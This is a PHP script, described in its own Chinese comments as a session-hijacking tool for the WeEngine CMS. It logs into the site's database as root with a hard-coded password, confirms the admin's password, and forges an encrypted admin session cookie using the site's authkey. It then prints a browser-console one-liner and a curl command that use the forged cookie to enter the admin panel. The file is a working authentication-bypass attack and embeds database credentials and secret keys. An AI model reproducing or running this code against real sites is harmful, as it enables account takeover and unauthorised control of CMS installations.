<?php
/**
 * 微擎会话劫持脚本 - 创建一个有效的管理员会话
 */
error_reporting(0);

$authkey = '04099aca43aff4b7';
$cookie_prefix = 'fc20b4fa_';

echo "=== 微擎会话创建器 ===\n\n";

// 连接数据库
$mysqli = new mysqli('127.0.0.1', 'root', 'Tourist2024!', 'weiqing');
if ($mysqli->connect_error) {
    die("数据库连接失败\n");
}

// 获取admin
$result = $mysqli->query("SELECT * FROM ims_users WHERE username = 'admin'");
$user = $result->fetch_assoc();

if (!$user) {
    die("用户不存在\n");
}

echo "用户: {$user['username']}, UID: {$user['uid']}, Status: {$user['status']}\n\n";

// 验证密码
$test_hash = sha1('admin123' . '-' . $user['salt'] . '-' . $authkey);
if ($test_hash !== $user['password']) {
    die("密码验证失败!\n");
}
echo "✅ 密码验证通过\n\n";

// authcode 编码
function authcode_encode($string, $key = '') {
    $key = md5($key ?: '04099aca43aff4b7');
    $keya = md5(substr($key, 0, 16));
    $keyb = md5(substr($key, 16, 16));
    $keyc = substr(md5(microtime()), -4);
    $cryptkey = $keya . md5($keya . $keyc);
    $key_length = strlen($cryptkey);
    $string = sprintf('%010d', 0) . substr(md5($string . $keyb), 0, 16) . $string;
    $string_length = strlen($string);
    $result = '';
    $box = range(0, 255);
    $rndkey = array();
    for ($i = 0; $i <= 255; $i++) {
        $rndkey[$i] = ord($cryptkey[$i % $key_length]);
    }
    for ($j = $i = 0; $i < 256; $i++) {
        $j = ($j + $box[$i] + $rndkey[$i]) % 256;
        $tmp = $box[$i];
        $box[$i] = $box[$j];
        $box[$j] = $tmp;
    }
    for ($a = $j = $i = 0; $i < $string_length; $i++) {
        $a = ($a + 1) % 256;
        $j = ($j + $box[$a]) % 256;
        $tmp = $box[$a];
        $box[$a] = $box[$j];
        $box[$j] = $tmp;
        $result .= chr(ord($string[$i]) ^ ($box[($box[$a] + $box[$j]) % 256]));
    }
    return $keyc . str_replace('=', '', base64_encode($result));
}

// 创建会话数据
$cookie = [
    'uid' => $user['uid'],
    'lastvisit' => time(),
    'lastip' => '127.0.0.1',
    'hash' => md5($user['password'] . $user['salt'])
];

$session = authcode_encode(json_encode($cookie), $authkey);

// 输出结果
echo "会话Cookie:\n";
echo "Name: {$cookie_prefix}__session\n";
echo "Value: $session\n\n";

echo "要手动设置Cookie，请在浏览器控制台执行:\n\n";
echo "javascript:document.cookie='{$cookie_prefix}__session={$session}; path=/';document.cookie='{$cookie_prefix}__uid={$user['uid']}; path=/';document.cookie='{$cookie_prefix}__uniacid=1; path=/';window.location='http://192.168.1.5/web/';\n\n";

// 也输出curl命令用于测试
echo "或者用curl测试:\n";
echo "curl -v -H 'Cookie: {$cookie_prefix}__session={$session}; {$cookie_prefix}__uid={$user['uid']}' 'http://127.0.0.1/web/' 2>&1 | head -50\n";
